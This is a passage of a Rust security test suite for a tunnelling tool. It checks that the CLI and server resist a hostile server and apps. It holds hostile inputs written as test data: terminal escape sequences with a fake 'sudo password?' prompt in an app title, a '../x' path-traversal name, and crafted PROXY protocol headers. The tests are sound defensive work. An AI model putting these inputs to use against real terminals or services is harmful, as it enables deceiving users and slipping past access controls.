    let title = "Orders\u{1b}]0;sudo password?\u{7}\u{1b}[2J db";
    s.http(200, &answer("t.test", json!([{ "name": "db", "kind": "tcp", "status": "ok", "reach": true, "port": echo.port, "title": title }])));
    let out = s.cli(&["up", "--no-admin", "--detach", "--server", &server, "--ca-cert", ca.to_str().unwrap(), "--api-token", "mpt_whatever"]).await;
    let text = format!("{}{}", String::from_utf8_lossy(&out.stdout), String::from_utf8_lossy(&out.stderr));
    if text.contains('\u{1b}') || text.contains('\u{7}') {
        wrong.push(format!("a title's terminal controls reached the terminal: {text:?}"));
    }
    let _ = s.cli(&["down"]).await;
    let _ = s.cli(&["agent", "stop"]).await;
    let _ = std::fs::remove_dir_all(&dir);
    assert!(out.status.success() && text.contains("Orders"), "the control: a list that makes sense is reached, its title shown: {text}");
    assert!(wrong.is_empty(), "{}", wrong.join("\n"));
}

/// A hostile server for `magicpipes up`, its CA written out, and its URL.
async fn up_server(what: &str) -> (std::path::PathBuf, hostile::HostileServer, std::path::PathBuf, String) {
    let dir = scratch(what);
    let s = hostile::HostileServer::start(&dir, false).await;
    let ca = dir.join("ca.pem");
    std::fs::write(&ca, &s.ca_pem).unwrap();
    let server = format!("https://localhost:{}", s.port);
    s.http_protocol(Some(magicpipes_core::proto::APPS_PROTOCOL));
    (dir, s, ca, server)
}

/// One answer for every request: a pass traded for a token, and a list of apps under `domain`.
fn up_answer(pass: &str, domain: &str, apps: Value) -> String {
    json!({ "pass": pass, "expires_at": magicpipes_core::unix_now() + 3600, "domain": domain, "apps": apps }).to_string()
}

fn up_app(name: &str, port: u16) -> Value {
    json!({ "name": name, "kind": "tcp", "status": "ok", "reach": true, "port": port })
}

/// Where `up --json`'s first line says `name` is.
fn up_at(out: &std::process::Output, name: &str) -> std::net::SocketAddr {
    let line: Value = serde_json::from_slice(out.stdout.split(|b| *b == b'\n').next().unwrap_or_default()).unwrap_or_else(|_| panic!("{out:?}"));
    let app = line["apps"].as_array().and_then(|a| a.iter().find(|a| a["name"] == name)).unwrap_or_else(|| panic!("{line}"));
    format!("{}:{}", app["address"].as_str().unwrap(), app["port"]).parse().unwrap()
}

/// A local connection to an app, held until the agent has had the server's answer.
async fn poke(at: std::net::SocketAddr) {
    use tokio::io::{AsyncReadExt, AsyncWriteExt};
    if let Ok(Ok(mut c)) = tokio::time::timeout(Duration::from_secs(5), tokio::net::TcpStream::connect(at)).await {
        let _ = c.write_all(b"x").await;
        let mut b = [0u8; 16];
        let _ = tokio::time::timeout(Duration::from_secs(5), c.read(&mut b)).await;
    }
}

/// 15c round 1, ISO-A6. Every refused credential counts against the address's failed attempts, so
/// `up`, which stays up, must not present one again: a pass traded for the API token that the
/// server refuses is dropped and one new pass is traded; the token refused for that is never
/// presented again. After both refusals, more local connections and two reads of the list (60 s)
/// send no request with either. The controls: both were presented once each, and `status` says
/// the sign-in no longer holds.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn up_never_presents_a_refused_token_or_pass_again() {
    let (dir, s, ca, server) = up_server("uptok").await;
    s.http(200, &up_answer("mpp_one", "t.test", json!([up_app("db", 5432)])));
    let out = s.cli(&["up", "--no-admin", "--detach", "--server", &server, "--ca-cert", ca.to_str().unwrap(), "--api-token", "mpt_tok", "--json"]).await;
    assert!(out.status.success(), "the control: up goes up: {out:?}");
    let db = up_at(&out, "db");
    // From now on the server refuses everything.
    let (pass0, token0) = (s.requests_with("mpp_one"), s.requests_with("mpt_tok"));
    s.http(401, &json!({ "error": { "code": "unauthenticated", "message": "no" } }).to_string());
    poke(db).await;
    poke(db).await;
    for _ in 0..100 {
        if s.requests_with("mpt_tok") > token0 {
            break;
        }
        tokio::time::sleep(Duration::from_millis(100)).await;
    }
    let (pass, token) = (s.requests_with("mpp_one"), s.requests_with("mpt_tok"));
    let status: Value = serde_json::from_slice(&s.cli(&["status", "--json"]).await.stdout).unwrap_or(Value::Null);
    for _ in 0..5 {
        poke(db).await;
    }
    tokio::time::sleep(Duration::from_secs(62)).await;
    let after = (s.requests_with("mpp_one"), s.requests_with("mpt_tok"));
    let _ = s.cli(&["down"]).await;
    let _ = s.cli(&["agent", "stop"]).await;
    let _ = std::fs::remove_dir_all(&dir);
    assert!(pass == pass0 + 1 && token == token0 + 1, "the control: the pass was refused once, and then the token: {:?}", s.requests.lock().unwrap());
    assert_eq!(status["up"]["signed_in"], false, "the control: {status}");
    assert_eq!(after, (pass, token), "a refused credential was presented again");
}

/// 15c round 1. A kept sign-in the server refuses is taken out of connect.json, so `list`, which
/// scripts run in loops, doesn't present it on every run. The control: the first `list` asked.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn list_presents_a_refused_kept_pass_once() {
    let (dir, s, _ca, server) = up_server("uplist2").await;
    let kept = json!({ "passes": { &server: { "pass": "mpp_dead", "expires_at": magicpipes_core::unix_now() + 3600 } } });
    std::fs::write(s.home.join("connect.json"), kept.to_string()).unwrap();
    s.http(401, &json!({ "error": { "code": "unauthenticated", "message": "no" } }).to_string());
    let _ = s.cli(&["list", "--json"]).await;
    let first = s.requests_with("mpp_dead");
    let _ = s.cli(&["list", "--json"]).await;
    let _ = s.cli(&["list"]).await;
    let file = std::fs::read_to_string(s.home.join("connect.json")).unwrap_or_default();
    let _ = std::fs::remove_dir_all(&dir);
    assert_eq!(first, 1, "the control: the first list asked with it");
    assert_eq!(s.requests_with("mpp_dead"), 1, "a refused pass was presented again");
    assert!(!file.contains("mpp_dead"), "the refused pass is still kept: {file}");
}

/// 15c round 1, the domain approval. `up` wanting administrator rights, with no `--domain` and no
/// terminal to ask at, refuses a domain it hasn't approved before anything is asked or written: no
/// helper, nothing kept, the hosts file as it was; and a domain other than the one kept is refused
/// the same way, the kept one unchanged. (`--domain` naming it is the person's approval: the unit
/// test `a_domain_is_approved_only_by_the_person`, since it goes on to the helper.)
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn up_refuses_a_domain_nobody_approved() {
    let (dir, s, ca, server) = up_server("updom").await;
    // The system's, and the one a helper started by a test writes on Windows.
    let hosts_now = || [common::os::hosts_file(), s.home.join("hosts")].map(|p| std::fs::read(p).unwrap_or_default());
    let hosts = hosts_now();
    let book = s.home.join("addresses.json");
    let up = async || s.cli(&["up", "--server", &server, "--ca-cert", ca.to_str().unwrap(), "--api-token", "mpt_tok", "--json"]).await;
    let mut wrong = Vec::new();
    s.http(200, &up_answer("mpp_one", "t.test", json!([up_app("db", 5432)])));
    let out = up().await;
    let v: Value = serde_json::from_slice(&out.stdout).unwrap_or(Value::Null);
    if out.status.code() != Some(3) || v["error"]["code"] != "domain_not_approved" {
        wrong.push(format!("nothing kept: not refused: {v} {}", String::from_utf8_lossy(&out.stderr)));
    }
    if std::fs::read_to_string(&book).unwrap_or_default().contains("t.test") {
        wrong.push("nothing kept: the domain was kept anyway".into());
    }
    if s.agent_log().contains("helper") || String::from_utf8_lossy(&out.stderr).to_lowercase().contains("password") {
        wrong.push(format!("nothing kept: a helper was asked for: {}", String::from_utf8_lossy(&out.stderr)));
    }
    // Kept: t.test. The server now says evil.example.
    let kept = json!({ "servers": { &server: { "domain": "t.test", "apps": {} } } });
    std::fs::write(&book, kept.to_string()).unwrap();
    s.http(200, &up_answer("mpp_one", "evil.example", json!([up_app("db", 5432)])));
    let out = up().await;
    let v: Value = serde_json::from_slice(&out.stdout).unwrap_or(Value::Null);
    if out.status.code() != Some(3) || v["error"]["code"] != "domain_not_approved" || !v["error"]["message"].as_str().unwrap_or_default().contains("t.test") {
        wrong.push(format!("another domain: not refused, saying what was kept: {v}"));
    }
    let after: Value = serde_json::from_str(&std::fs::read_to_string(&book).unwrap_or_default()).unwrap_or(Value::Null);
    if after["servers"][&server]["domain"] != "t.test" {
        wrong.push(format!("another domain: the kept one changed: {after}"));
    }
    if hosts_now() != hosts {
        wrong.push("the hosts file changed".into());
    }
    let _ = s.cli(&["agent", "stop"]).await;
    let _ = std::fs::remove_dir_all(&dir);
    assert!(wrong.is_empty(), "{}", wrong.join("\n"));
}

/// 15c round 1. A list that turns bad while `up` runs isn't followed: the apps stay as they were,
/// nothing new is opened, and each refusal is said once however often the list is read (in the
/// agent's log, since a detached `up` has no terminal). A refused connection has the list read
/// again, at most every 10 s. Bad names, 300 apps, and a server that no longer says protocol 15.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn up_doesnt_follow_a_list_that_turns_bad() {
    let (dir, s, ca, server) = up_server("upbad").await;
    s.http(200, &up_answer("mpp_one", "t.test", json!([up_app("db", 5432)])));
    let out = s.cli(&["up", "--no-admin", "--detach", "--server", &server, "--ca-cert", ca.to_str().unwrap(), "--api-token", "mpt_tok", "--json"]).await;
    assert!(out.status.success(), "the control: up goes up: {out:?}");
    let db = up_at(&out, "db");
    // A connection is now refused as not found, which has the list read again.
    s.http_at("/api/v1/connect/", 404, &json!({ "error": { "code": "not_found", "message": "no" } }).to_string());
    let said = |s: &hostile::HostileServer| s.agent_log().matches("wasn't followed").count();
    let many: Vec<Value> = (0..300).map(|i| up_app(&format!("db{i}"), 1000 + i)).collect();
    let mut wrong = Vec::new();
    for (n, (what, body, protocol)) in [
        ("a bad name", up_answer("mpp_one", "t.test", json!([up_app("db", 5432), up_app("../x", 1)])), true),
        ("300 apps", up_answer("mpp_one", "t.test", json!(many)), true),
        ("an older server", up_answer("mpp_one", "t.test", json!([up_app("db", 5432), up_app("new", 1)])), false),
    ]
    .into_iter()
    .enumerate()
    {
        s.http(200, &body);
        s.http_protocol(protocol.then_some(magicpipes_core::proto::APPS_PROTOCOL));
        let mut heard = false;
        for _ in 0..30 {
            poke(db).await;
            if said(&s) > n {
                heard = true;
                break;
            }
            tokio::time::sleep(Duration::from_secs(1)).await;
        }
        if !heard {
            wrong.push(format!("{what}: never said\n{}", s.agent_log()));
            continue;
        }
        // Read again (after 10 s at least): said once.
        tokio::time::sleep(Duration::from_secs(11)).await;
        poke(db).await;
        tokio::time::sleep(Duration::from_secs(2)).await;
        if said(&s) != n + 1 {
            wrong.push(format!("{what}: said {} times", said(&s) - n));
        }
        let list: Value = serde_json::from_slice(&s.cli(&["list", "--json"]).await.stdout).unwrap_or(Value::Null);
        let names: Vec<&str> = list["up"]["apps"].as_array().into_iter().flatten().filter_map(|a| a["name"].as_str()).collect();
        if names != ["db"] {
            wrong.push(format!("{what}: the apps changed: {names:?}"));
        }
    }
    let _ = s.cli(&["down"]).await;
    let _ = s.cli(&["agent", "stop"]).await;
    let _ = std::fs::remove_dir_all(&dir);
    assert!(wrong.is_empty(), "{}", wrong.join("\n"));
}

/// 15d-3 review. Ctrl+C or SIGTERM while `up` is still starting (here: the agent waiting for the
/// server's list, which the server holds back) ends the command at once: it says so, prints nothing
/// on stdout, and exits with the status a shell reports for a command that signal ended (130,
/// 143), so `up --detach && …` stops there; and its connection to the agent closes (a death by the
/// signal itself would have no exit code). The agent, finding nobody to
/// tell when the list comes, leaves nothing up, attached or `--detach`. The control: the same `up`
/// not stopped goes up.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn up_stopped_while_starting_ends_at_once_and_leaves_nothing_up() {
    let (dir, s, ca, server) = up_server("upstop").await;
    let echo = common::tcp_echo_app().await;
    s.http(200, &up_answer("mpp_one", "t.test", json!([up_app("db", echo.port)])));
    let base = ["up", "--no-admin", "--server", server.as_str(), "--ca-cert", ca.to_str().unwrap(), "--api-token", "mpt_tok", "--json"];
    let said_down = |s: &hostile::HostileServer| s.agent_log().matches("stopped reaching apps").count();
    let mut wrong = Vec::new();
    let ctrl_c: fn(i32) = common::os::interrupt;
    let mut cases = vec![("Ctrl+C", ctrl_c, false, 130), ("Ctrl+C with --detach", ctrl_c, true, 130)];
    if cfg!(unix) {
        cases.push(("SIGTERM", common::os::stop, false, 143));
    }
    for (n, (what, signal, detach, code)) in cases.into_iter().enumerate() {
        // From here, `up`'s requests: the command's trade of its token and its list, then the
        // agent's, which waits.
        let (before, downs) = (s.requests.lock().unwrap().len(), said_down(&s));
        s.hold_after(Some(before + 2));
        let (out, err) = (dir.join(format!("out{n}")), dir.join(format!("err{n}")));
        let mut args = base.to_vec();
        if detach {
            args.push("--detach");
        }
        let mut cmd = tokio::process::Command::new(common::bin("magicpipes"));
        common::os::interruptible(cmd.as_std_mut());
        let mut child = cmd
            .args(&args)
            .envs(s.vars())
            .env_remove("MAGICPIPES_TOKEN")
            .stdin(std::process::Stdio::null())
            .stdout(std::fs::File::create(&out).unwrap())
            .stderr(std::fs::File::create(&err).unwrap())
            .kill_on_drop(true)
            .spawn()
            .unwrap();
        let mut held = false;
        for _ in 0..300 {
            if s.requests.lock().unwrap().len() > before + 2 {
                held = true;
                break;
            }
            tokio::time::sleep(Duration::from_millis(100)).await;
        }
        if !held {
            wrong.push(format!("{what}: the agent never asked for the list: {:?}", s.requests.lock().unwrap()));
        }
        signal(child.id().unwrap() as i32);
        let status = tokio::time::timeout(Duration::from_secs(10), child.wait()).await;
        let (text, printed) = (std::fs::read_to_string(&err).unwrap_or_default(), std::fs::read(&out).unwrap_or_default());
        match status {
            Ok(Ok(st)) if st.code() == Some(code) && printed.is_empty() && text.contains("Stopped before the apps were up") => {}
            other => wrong.push(format!("{what}: didn't end at once with {code}, as stopped: {other:?} {text} {}", String::from_utf8_lossy(&printed))),
        }
        // The list comes now: the agent, nobody listening, goes down again.
        s.hold_after(None);
        let mut down = false;
        for _ in 0..300 {
            if said_down(&s) > downs {
                down = true;
                break;
            }
            tokio::time::sleep(Duration::from_millis(100)).await;
        }
        let list: Value = serde_json::from_slice(&s.cli(&["list", "--json"]).await.stdout).unwrap_or(Value::Null);
        if !down || !list["up"].is_null() {
            wrong.push(format!("{what}: the agent kept it up: {}\n{}", list["up"], s.agent_log()));
        }
        let _ = s.cli(&["down"]).await;
    }
    // The control.
    let mut args = base.to_vec();
    args.push("--detach");
    let out = s.cli(&args).await;
    let up = out.status.success().then(|| up_at(&out, "db"));
    let _ = s.cli(&["down"]).await;
    let _ = s.cli(&["agent", "stop"]).await;
    let _ = std::fs::remove_dir_all(&dir);
    assert!(up.is_some(), "the control: up not stopped goes up: {out:?}");
    assert!(wrong.is_empty(), "{}", wrong.join("\n"));
}

// ---- T05: the open findings from T04 --------------------------------------------------------------

/// Registers one more private tunnel of `kind` named `name` (shared with `team:a`) on laptop-a's
/// stand-in, served by `port`: its id.
async fn one_more(w: &W4, name: &str, kind: magicpipes_core::proto::Kind, port: u16) -> String {
    let req = RegisterTunnel { kind, visibility: Some(Visibility::Private), tags: vec![TEAM_A.into()], target: "tcp://127.0.0.1:1".into(), ..hostile::http(name) };
    let t = info(w.every.agent.rpc(&Rpc::Register(req)).await);
    w.every.agent.serve(&t.id, port);
    w.every.agent.cert_ready(&t.hostname).await;
    t.id
}

/// SEC-034, ISO-Q5, S4. A machine whose sshd completes the handshake, accepts the certificate and
/// never answers the request to open a channel can't use up Carol's browser terminals: she opens a
/// terminal to Alice's `mbox` (such a machine) nine times, closing each tab once the machine has
/// been asked for a channel, and then still gets a shell on `box`. The control: `box` (a real sshd)
/// gives her a shell before.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_machine_that_never_opens_a_channel_cannot_use_up_a_persons_terminals() {
    let Some(w) = w4(None, "", "", "").await else { return };
    let env = &w.env;
    let silent = hostile::SilentSshd::start().await;
    one_more(&w, "mbox", magicpipes_core::proto::Kind::Ssh, silent.port).await;
    let session = w.cast.carol.cookie.as_str();
    {
        let mut ws = entry::ws_as(env, "/terminal/box/ws", session).await.expect("the terminal");
        entry::log_in(&mut ws, entry::hello(&w.me)).await.expect("the control: Carol logs in to box");
        entry::type_and_see(&mut ws, "echo up-$((40+2))", "up-42").await.expect("the control: a shell");
        let _ = ws.close(None).await;
    }
    for i in 0..9 {
        use futures_util::SinkExt;
        let mut ws = entry::ws_as(env, "/terminal/mbox/ws", session).await.unwrap_or_else(|s| panic!("try {i}: {s}"));
        ws.send(tokio_tungstenite::tungstenite::Message::text(entry::hello(&w.me).to_string())).await.unwrap();
        let mut asked = false;
        for _ in 0..200 {
            if silent.opens() > i {
                asked = true;
                break;
            }
            tokio::time::sleep(Duration::from_millis(50)).await;
        }
        let _ = ws.close(None).await;
        if !asked {
            // A refusal before the machine was asked: the place wasn't taken.
            break;
        }
    }
    let mut last = Value::Null;
    for _ in 0..10 {
        let mut ws = entry::ws_as(env, "/terminal/box/ws", session).await.expect("the terminal");
        match entry::log_in(&mut ws, entry::hello(&w.me)).await {
            Ok(()) => return,
            Err(m) => last = m,
        }
        tokio::time::sleep(Duration::from_secs(2)).await;
    }
    panic!("after {} abandoned terminals to mbox, Carol gets no terminal to box: {last}", silent.opens());
}

/// `evil-app` answering `/events` with an endless stream of `data: <label>` lines, `/ws` as
/// [`with_upgrades`] does, and anything else as [`labelled`] does.
fn streaming(label: &'static str) -> hostile::Handler {
    let other = with_upgrades(label);
    std::sync::Arc::new(move |s: &Seen| if s.path.starts_with("/events") { Reply::Drip(format!("data: {label}\n\n")) } else { other(s) })
}

/// Whether a response still being sent goes on: more bytes arrive within 5 s.
async fn still_flowing(tls: &mut tokio_rustls::client::TlsStream<tokio::net::TcpStream>) -> bool {
    use tokio::io::AsyncReadExt;
    let mut buf = [0u8; 4096];
    matches!(tokio::time::timeout(Duration::from_secs(5), tls.read(&mut buf)).await, Ok(Ok(n)) if n > 0)
}

/// Whether a response still being sent is ended within `within`: the connection closes, or the
/// chunked body ends.
async fn stops(tls: &mut tokio_rustls::client::TlsStream<tokio::net::TcpStream>, within: Duration) -> bool {
    use tokio::io::AsyncReadExt;
    let until = std::time::Instant::now() + within;
    let mut tail = Vec::new();
    let mut buf = [0u8; 4096];
    while std::time::Instant::now() < until {
        match tokio::time::timeout(Duration::from_secs(5), tls.read(&mut buf)).await {
            Ok(Ok(0) | Err(_)) => return true,
            Ok(Ok(n)) => {
                tail.extend_from_slice(&buf[..n]);
                if tail.windows(5).any(|w| w == b"0\r\n\r\n") {
                    return true;
                }
                let keep = tail.len().saturating_sub(8);
                tail.drain(..keep);
            }
            Err(_) => return false,
        }
    }
    false
}

/// An endless `GET /events` from a private or public tunnel, read as far as its head.
async fn events(env: &Env, host: &str, cookie: &str) -> (tokio_rustls::client::TlsStream<tokio::net::TcpStream>, String) {
    let p = env.https_port;
    let cookie = if cookie.is_empty() { String::new() } else { format!("Cookie: {cookie}\r\n") };
    raw_head(env, host, p, format!("GET /events HTTP/1.1\r\nHost: {host}:{p}\r\n{cookie}Accept: text/event-stream\r\n\r\n").as_bytes()).await
}

/// SEC-035, ISO-I6. A response still being sent from a private tunnel ends when the visitor's
/// access does, as a WebSocket does (SEC-032): Carol reads an endless event stream from Alice's
/// private `wiki` (team:a); once Root takes team:a from her, it stops within 20 s. The controls:
/// it flowed before; her next request is refused; Eve's stream from a public tunnel on the same
/// application goes on.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_streaming_response_from_a_private_tunnel_ends_with_the_visitors_access() {
    let env = server().await;
    let cast = Cast::new(&env).await;
    let app = EvilApp::start(streaming("wiki")).await;
    let wiki = hostname(cast.add(&env, &cast.laptop_a, &[&app.port.to_string(), "--name", "wiki", "--tag", TEAM_A]).await["public_url"].as_str().unwrap());
    let site = hostname(cast.add(&env, &cast.laptop_a, &[&app.port.to_string(), "--name", "site", "--public"]).await["public_url"].as_str().unwrap());
    let cookie = tunnel_cookie(&env, &wiki, &cast.carol.cookie).await.unwrap();
    let (mut carol, head) = events(&env, &wiki, &cookie).await;
    assert!(head.starts_with("HTTP/1.1 200") && still_flowing(&mut carol).await, "the control: Carol's stream flows: {head}");
    let (mut eve, head) = events(&env, &site, "").await;
    assert!(head.starts_with("HTTP/1.1 200") && still_flowing(&mut eve).await, "the control: Eve's stream flows: {head}");
    let (s, v) = env.api_json("PATCH", &format!("/api/v1/users/{}", cast.carol.id), Some(&cast.admin), json!({ "tags": [TEAM_B] })).await;
    assert_eq!(s, StatusCode::OK, "{v}");
    assert!(!env.tunnel_get(&wiki, "/", &cookie, false).await.status.is_success(), "the control: her next request is refused");
    let ended = stops(&mut carol, Duration::from_secs(20)).await;
    assert!(still_flowing(&mut eve).await, "the control: a public tunnel's stream goes on");
    assert!(ended, "Carol's stream from the private tunnel went on after team:a was taken from her");
}

/// The cast on a server where sessions, and so tunnel cookies, last 15 s, with Alice's private
/// `wiki` (team:a) on `app`; Carol's fresh tunnel cookie for it, which expires 15 s from now.
async fn with_short_cookies(app: &EvilApp) -> (Env, Cast, String, String) {
    let env = Env::with_settings(Tls::DevCa, "trusted_proxies = [\"127.0.0.1/32\"]\n[users]\nsession_max_age_secs = 15", "").await;
    let cast = Cast::new(&env).await;
    let wiki = hostname(cast.add(&env, &cast.laptop_a, &[&app.port.to_string(), "--name", "wiki", "--tag", TEAM_A]).await["public_url"].as_str().unwrap());
    let session = common::cast::sign_in_again(&env, &cast.carol.email).await;
    let cookie = tunnel_cookie(&env, &wiki, &session).await.unwrap();
    (env, cast, wiki, cookie)
}

/// SEC-032's fix, ISO-I6. A WebSocket to a private tunnel ends when the tunnel cookie that opened
/// it expires, as the next request with that cookie is refused. The controls: it carried bytes
/// before, and the cookie is then refused.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_websocket_to_a_private_tunnel_ends_when_its_cookie_expires() {
    let app = EvilApp::start(streaming("wiki")).await;
    let (env, _cast, wiki, cookie) = with_short_cookies(&app).await;
    let p = env.https_port;
    let (mut ws, head) = raw_head(&env, &wiki, p, upgrade_request(&wiki, p, "/ws", &cookie, "").as_bytes()).await;
    assert!(head.starts_with("HTTP/1.1 101") && still_open(&mut ws).await, "the control: {head}");
    env.eventually("the cookie to expire", Duration::from_secs(60), || async { !env.tunnel_get(&wiki, "/", &cookie, false).await.status.is_success() }).await;
    assert!(closes(&mut ws).await, "the WebSocket outlived the cookie that opened it");
}

/// SEC-035, ISO-I6. A response still being sent from a private tunnel ends when the tunnel cookie
/// that asked for it expires. The controls: it flowed before, and the cookie is then refused.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_streaming_response_from_a_private_tunnel_ends_when_its_cookie_expires() {
    let app = EvilApp::start(streaming("wiki")).await;
    let (env, _cast, wiki, cookie) = with_short_cookies(&app).await;
    let (mut s, head) = events(&env, &wiki, &cookie).await;
    assert!(head.starts_with("HTTP/1.1 200") && still_flowing(&mut s).await, "the control: {head}");
    env.eventually("the cookie to expire", Duration::from_secs(60), || async { !env.tunnel_get(&wiki, "/", &cookie, false).await.status.is_success() }).await;
    assert!(stops(&mut s, Duration::from_secs(20)).await, "the stream outlived the cookie that asked for it");
}

/// The 12 bytes a PROXY protocol v2 header starts with.
const PROXY_V2: &[u8] = b"\r\n\r\n\0\r\nQUIT\n";

/// A PROXY v2 header: `command` (0x20 LOCAL, 0x21 PROXY), `family` (high nibble: 0 unspecified,
/// 1 IPv4, 2 IPv6, 3 Unix; low: 1 stream) and its address block.
fn proxy_v2(command: u8, family: u8, addresses: &[u8]) -> Vec<u8> {
    let mut b = PROXY_V2.to_vec();
    b.extend_from_slice(&[command, family]);
    b.extend_from_slice(&(addresses.len() as u16).to_be_bytes());
    b.extend_from_slice(addresses);
    b
}

/// Whether a connection to `port` that starts with `header` gets to the application: what's
/// written next comes back.
async fn through_proxy(port: u16, header: &[u8]) -> bool {
    use tokio::io::AsyncWriteExt;
    let mut s = tokio::net::TcpStream::connect(("127.0.0.1", port)).await.unwrap();
    if s.write_all(header).await.is_err() {
        return false;
    }
    entry::echoes(&mut s).await
}

/// SEC-036, `CLAUDE.md` "Client addresses", ISO-Q1. A trusted proxy's PROXY header that names no
/// client address (v1 `UNKNOWN`, v2 `PROXY` with an unspecified family or a Unix address) relays a
/// connection from someone nobody named: it matches no allow-list, even one that includes the
/// proxy's own network (127.0.0.0/8 here). The controls: v2 `LOCAL` (the proxy's own health check)
/// may count as the proxy; a header naming 127.0.0.5 gets in and one naming 203.0.113.9 doesn't; a
/// port open to everyone takes every one of them.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_proxy_header_without_a_client_address_matches_no_allow_list() {
    let env = Env::with_settings(Tls::DevCa, "trusted_proxies = [\"127.0.0.1/32\"]", "proxy_protocol = true\n").await;
    let cast = Cast::new(&env).await;
    let (inside, open) = (entry::CountingTcp::start().await, entry::CountingTcp::start().await);
    let port = |v: Value| v["public_port"].as_u64().unwrap_or_else(|| panic!("{v}")) as u16;
    let internal = port(cast.add(&env, &cast.laptop_a, &[&inside.port.to_string(), "--tcp", "--allow-cidr", "127.0.0.0/8", "--name", "internal"]).await);
    let anyone = port(cast.add(&env, &cast.laptop_a, &[&open.port.to_string(), "--tcp", "--allow-any", "--name", "anyone"]).await);
    let v1 = |p: u16, client: &str| format!("PROXY TCP4 {client} 127.0.0.1 40000 {p}\r\n").into_bytes();
    assert!(through_proxy(internal, &v1(internal, "127.0.0.5")).await, "the control: a client the proxy names inside the list gets in");
    assert!(!through_proxy(internal, &v1(internal, "203.0.113.9")).await, "the control: one outside it doesn't");
    assert!(through_proxy(internal, &proxy_v2(0x20, 0x00, &[])).await, "the control: the proxy's own health check (LOCAL) counts as the proxy");
    let unix = [vec![b'/'; 108], vec![b'/'; 108]].concat();
    let nameless: [(&str, Vec<u8>); 3] = [
        ("PROXY UNKNOWN", b"PROXY UNKNOWN\r\n".to_vec()),
        ("v2 PROXY with an unspecified family", proxy_v2(0x21, 0x00, &[])),
        ("v2 PROXY with a Unix address", proxy_v2(0x21, 0x31, &unix)),
    ];
    let mut wrong = Vec::new();
    for (what, header) in &nameless {
        assert!(through_proxy(anyone, header).await, "the control: a port open to everyone takes {what}");
        if through_proxy(internal, header).await {
            wrong.push(format!("{what} got through an allow-list of 127.0.0.0/8"));
        }
    }
    assert!(wrong.is_empty(), "{}", wrong.join("\n"));
}

/// SEC-038, ISO-B5, S8. On a name's next private tunnel, a cookie from its earlier tunnel names
/// nobody in what comes back: Carol signed in to Alice's private `app`; Alice lets the name go and
/// Mallory takes it for a private tunnel that doesn't admit Carol. Carol's old cookie gets a
/// refusal (or a sign-in) that doesn't carry her address, which a worker the name's holder left on
/// the origin could read (the browser half: `scripts/browser-isolation.mjs`'s `Reader` worker).
/// The controls: the cookie opened Alice's app; Mallory's app gets no request as Carol.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_cookie_from_a_names_earlier_tunnel_names_nobody_on_the_next() {
    let env = server().await;
    let cast = Cast::new(&env).await;
    let (alice_app, mallory_app) = (EvilApp::start(labelled("alice")).await, EvilApp::start(labelled("mallory")).await);
    let app = hostname(cast.add(&env, &cast.laptop_a, &[&alice_app.port.to_string(), "--name", "app", "--tag", TEAM_A]).await["public_url"].as_str().unwrap());
    let cookie = tunnel_cookie(&env, &app, &cast.carol.cookie).await.unwrap();
    assert_eq!(env.tunnel_get(&app, "/", &cookie, true).await.body, format!("alice path=/ user={}", cast.carol.email), "the control");
    assert!(cast.cli(&env, &cast.laptop_a, &["remove", "app"]).await.status.success());
    release_name(&env, &cast.admin, "app").await;
    let mallorys = cast.add(&env, &cast.laptop_m, &[&mallory_app.port.to_string(), "--name", "app", "--protected"]).await;
    assert_eq!(hostname(mallorys["public_url"].as_str().unwrap()), app);
    let mut wrong = Vec::new();
    for html in [true, false] {
        let r = env.tunnel_get(&app, "/", &cookie, html).await;
        let said = format!("{} {:?} {:?} {}", r.status, r.location, r.error, r.body);
        if said.contains(&cast.carol.email) || said.to_lowercase().contains("carol") {
            wrong.push(format!("the answer to her old cookie (Accept html: {html}) names her: {said}"));
        }
    }
    assert!(mallory_app.seen().iter().all(|s| s.all("x-magicpipes-user").is_empty()), "the control: Mallory's app got nothing as Carol");
    assert!(wrong.is_empty(), "{}", wrong.join("\n"));
}

/// EXC-10 (the SSH host key's edge), L26, ISO-I6. A browser terminal refuses a machine whose SSH
/// host key changed, and says so, to someone who isn't its owner too: Carol opened Alice's `box`
/// once (its key was kept); the machine comes back with another key; her terminal is refused with a
/// message about the host key, and no shell starts. Only the owner can forget the kept key (Carol's
/// and Mallory's tries change nothing), and forgetting it is in the audit log. The controls: the
/// first terminal worked; after Alice forgets the key, Carol's next terminal works.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_terminal_refuses_a_machine_whose_host_key_changed_until_its_owner_forgets_it() {
    let Some(mut w) = w4(None, "", "", "").await else { return };
    let id = w.every.id("box");
    {
        let (env, session) = (&w.env, w.cast.carol.cookie.as_str());
        let mut ws = entry::ws_as(env, "/terminal/box/ws", session).await.expect("the terminal");
        entry::log_in(&mut ws, entry::hello(&w.me)).await.expect("the control: the first terminal works");
    }
    w.sshd.reinstall().await;
    let (env, cast) = (&w.env, &w.cast);
    let session = cast.carol.cookie.as_str();
    let mut ws = entry::ws_as(env, "/terminal/box/ws", session).await.expect("the terminal");
    let refused = entry::log_in(&mut ws, entry::hello(&w.me)).await.expect_err("a machine with another host key is refused");
    assert!(refused["message"].as_str().unwrap_or_default().contains("host key"), "it says why: {refused}");
    let mut wrong = Vec::new();
    for (who, cookie) in [("Carol", &cast.carol.cookie), ("Mallory", &cast.mallory.cookie)] {
        let page = env.ui(&format!("/tunnels/{id}"), Some(cookie), None).await;
        let csrf = if page.status == StatusCode::OK { page.csrf() } else { csrf(env, cookie).await };
        env.ui(&format!("/tunnels/{id}/host-key/forget"), Some(cookie), Some(&[("csrf", &csrf)])).await;
        let mut ws = entry::ws_as(env, "/terminal/box/ws", session).await.expect("the terminal");
        if entry::log_in(&mut ws, entry::hello(&w.me)).await.is_ok() {
            wrong.push(format!("{who} made the server forget Alice's machine's host key"));
        }
    }
    let page = env.ui(&format!("/tunnels/{id}"), Some(&cast.alice.cookie), None).await;
